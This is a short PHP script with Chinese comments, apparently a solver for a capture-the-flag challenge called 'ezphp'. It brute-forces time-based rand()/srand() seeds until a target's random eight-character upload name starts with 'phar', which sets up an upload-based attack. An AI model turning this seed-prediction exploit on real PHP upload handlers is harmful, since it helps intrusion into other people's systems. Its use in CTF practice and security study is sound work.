<?php
// ezphp：爆破 $filename 使 generateRandomString(8) 以 "phar" 开头
// 注意：源码里 generateRandomString 用 rand()，所以必须 srand() 而不是 mt_srand()
function generateRandomString($length = 8) {
    $chars = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    $s = '';
    for ($i = 0; $i < $length; $i++) $s .= $chars[rand(0, strlen($chars) - 1)];
    return $s;
}

$time = date('Hi');
for ($i = 0; $i < 1000000; $i++) {
    $seed = (int)($time . $i);
    mt_srand($seed);
    srand($seed);
    $rs = generateRandomString(8);
    if (substr($rs, 0, 4) === 'phar') {
        echo "filename = $i\nrandomStr = $rs\nuploadName = $time.$rs.jpg\n";
        exit;
    }
}
echo "not found\n";
